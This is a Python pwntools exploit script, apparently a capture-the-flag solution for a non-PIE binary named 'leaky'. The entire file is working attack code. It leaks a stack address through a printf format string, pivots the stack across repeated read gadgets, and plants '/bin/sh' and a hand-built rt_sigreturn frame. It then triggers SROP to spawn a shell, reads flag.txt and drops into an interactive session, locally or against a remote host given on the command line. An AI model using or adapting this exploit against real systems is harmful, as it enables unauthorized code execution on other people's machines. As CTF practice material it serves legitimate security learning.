#!/usr/bin/env python3
from pwn import *
import os
import re
import sys

context.clear(arch='amd64', os='linux')
context.log_level = os.environ.get('LOG', 'info')

HERE = os.path.dirname(os.path.abspath(__file__))
EXE = os.path.join(HERE, 'leaky')
LIBC_CANDIDATES = [
    os.path.join(HERE, 'libc.so.6'),
]
LD_CANDIDATES = [
    os.path.join(HERE, 'ld-linux-x86-64.so.2'),
]
LIBC = next((p for p in LIBC_CANDIDATES if os.path.exists(p)), None)
LD = next((p for p in LD_CANDIDATES if os.path.exists(p)), None)

# Binary gadgets / code addresses. The binary is non-PIE.
CHALLENGE  = 0x4011b3
READ_PART  = 0x40120a      # lea buf; read(0, buf, 0x60); printf(buf); leave; ret
RET        = 0x40101a      # stack alignment before returning to challenge()
SYSCALL    = 0x4011ae      # syscall inside do_syscall()


def qword(x: int) -> bytes:
    return p64(x & 0xffffffffffffffff)


def make_rt_frame(binsh: int, rsp_after: int) -> bytes:
    """Minimal amd64 rt_sigreturn frame for execve('/bin/sh', 0, 0).

    This is equivalent to pwntools' SigreturnFrame layout, written manually so
    the exploit is not sensitive to pwntools version differences.
    """
    f = bytearray(248)

    def q(off: int, val: int) -> None:
        f[off:off + 8] = qword(val)

    # Offsets inside ucontext.uc_mcontext / struct sigcontext on amd64.
    q(0x68, binsh)       # rdi
    q(0x70, 0)           # rsi
    q(0x88, 0)           # rdx
    q(0x90, 59)          # rax = SYS_execve
    q(0xa0, rsp_after)   # rsp after sigreturn
    q(0xa8, SYSCALL)     # rip = syscall gadget
    q(0xb0, 0x202)       # eflags
    q(0xb8, 0x002b000000000033)  # cs, gs, fs, ss
    q(0xe0, 0)           # fpstate = NULL
    return bytes(f)


def cont(first: bytes, next_rbp: int, next_ret: int, tail: bytes = b'', pad: bytes = b'B') -> bytes:
    """Payload for one READ_PART invocation.

    The read buffer is rbp-0x10 and only 0x60 bytes are read.
    Layout:
      +0x00: printf string, NUL-terminated within first 16 bytes
      +0x10: rbp value popped by leave
      +0x18: rip value popped by ret
      +0x20: optional controlled data
    """
    assert len(first) <= 16
    payload = first + b'\x00' * (16 - len(first))
    payload += qword(next_rbp)
    payload += qword(next_ret)
    payload += tail
    return payload.ljust(0x60, pad)


def final_payload(frame: bytes) -> bytes:
    # printf prints exactly 15 bytes, so rax = 15 = SYS_rt_sigreturn.
    # After leave; ret, rsp points to the start of the frame and rip=SYSCALL.
    payload = b'A' * 15 + b'\x00'
    payload += qword(0xdeadbeefdeadbeef)  # rbp after leave, irrelevant
    payload += qword(SYSCALL)
    payload += frame[:64]
    return payload.ljust(0x60, b'C')


def start():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))

    if LD and LIBC:
        return process([LD, EXE], cwd=HERE, env={'LD_PRELOAD': LIBC})
    return process([EXE], cwd=HERE)


def send_stage(io, payload: bytes, marker: bytes | None = None) -> None:
    io.send(payload)
    if marker is not None:
        io.recvuntil(marker, timeout=3)


def main():
    io = start()

    # Stage 0: leak the stack buffer through printf's leftover RSI, then return
    # to challenge() through a one-byte ret gadget to preserve stack alignment.
    io.recvuntil(b'Welcome! Enter input:')
    leak_payload = cont(b'%1$p|', 0xdeadbeefdeadbeef, RET, qword(CHALLENGE), pad=b'L')
    io.send(leak_payload)

    leak_blob = io.recvuntil(b'|', timeout=3)
    m = re.search(rb'0x[0-9a-fA-F]+', leak_blob)
    if not m:
        log.failure(f'Could not parse stack leak from: {leak_blob!r}')
        io.close()
        return

    leak = int(m.group(0), 16)
    log.success(f'stack leak = {hex(leak)}')

    # Use a lower part of the same stack mapping as our work area.
    # DUMMY is a high scratch frame used to keep libc calls away from the data
    # chunks we are writing.
    base = (leak - 0x10000) & ~0xf
    dummy = (leak - 0x4000) & ~0xf
    binsh = base + 0x700
    frame_addr = base + 0x800

    log.info(f'base      = {hex(base)}')
    log.info(f'dummy     = {hex(dummy)}')
    log.info(f'/bin/sh   = {hex(binsh)}')
    log.info(f'rt frame  = {hex(frame_addr)}')

    frame = make_rt_frame(binsh, base + 0x1200)

    t_high = frame_addr + 160   # writes frame[192:248]
    t_mid  = frame_addr + 96    # writes frame[128:192]
    t_low  = frame_addr + 32    # writes frame[64:128]
    t_fin  = frame_addr - 32    # final write of frame[0:64] and trigger SROP

    # Consume the prompt printed by the second challenge() call, if it is still pending.
    try:
        io.recvuntil(b'Welcome! Enter input:', timeout=1)
    except EOFError:
        pass

    # 1. Pivot the next READ_PART write into the stack work area.
    send_stage(io, cont(b'P', binsh + 0x10, READ_PART), b'P')

    # 2. Plant '/bin/sh\0', then use alternating dummy/data writes so read()/printf()
    # never use a stack pointer overlapping the chunk currently being overwritten.
    send_stage(io, cont(b'/bin/sh\x00', dummy + 0x10, READ_PART), b'/bin/sh')

    send_stage(io, cont(b'D', t_high + 0x10, READ_PART), b'D')
    send_stage(io, cont(b'H', dummy + 0x10, READ_PART, frame[192:248]), b'H')

    send_stage(io, cont(b'D', t_mid + 0x10, READ_PART), b'D')
    send_stage(io, cont(b'M', dummy + 0x10, READ_PART, frame[128:192]), b'M')

    send_stage(io, cont(b'D', t_low + 0x10, READ_PART), b'D')
    send_stage(io, cont(b'L', dummy + 0x10, READ_PART, frame[64:128]), b'L')

    send_stage(io, cont(b'D', t_fin + 0x10, READ_PART), b'D')

    # 3. Final READ_PART invocation prints 15 bytes -> rax=SYS_rt_sigreturn,
    # then returns to syscall with rsp pointing at the frame.
    send_stage(io, final_payload(frame), b'A' * 15)

    # We now have /bin/sh. Ask it to print the flag, then leave interactive mode.
    io.sendline(b'cat flag.txt')
    data = io.recvrepeat(1.5)
    if data:
        print(data.decode(errors='replace'))
    io.interactive()


if __name__ == '__main__':
    main()
